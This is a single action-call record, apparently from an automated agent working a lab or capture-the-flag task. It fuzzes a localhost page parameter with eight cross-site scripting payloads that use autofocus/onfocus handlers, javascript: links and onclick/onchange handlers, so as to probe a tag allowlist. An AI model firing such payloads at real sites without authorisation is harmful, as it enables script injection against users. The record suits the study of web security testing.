# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"keyword":"Failed","max-requests":8,"query":{"name":"{{params(payload)}}"},"url":"http://127.0.0.1:32816/page","variables":{"payload":["\u003cp\u003ealert('XSS')\u003c/p\u003e","\u003cdiv\u003ealert('XSS')\u003c/div\u003e","\u003ckeygen autofocus onfocus=alert('XSS')\u003e","\u003cmath href=javascript:alert('XSS')\u003ex\u003c/math\u003e","\u003cinput autofocus onfocus=alert('XSS')\u003e","\u003cbutton onclick=alert('XSS')\u003ex","\u003ctextarea onfocus=alert('XSS') autofocus\u003e","\u003cselect onchange=alert('XSS')\u003e\u003coption\u003e"]}},"identifier":"xss_tag_allowlist_probe1"}
```

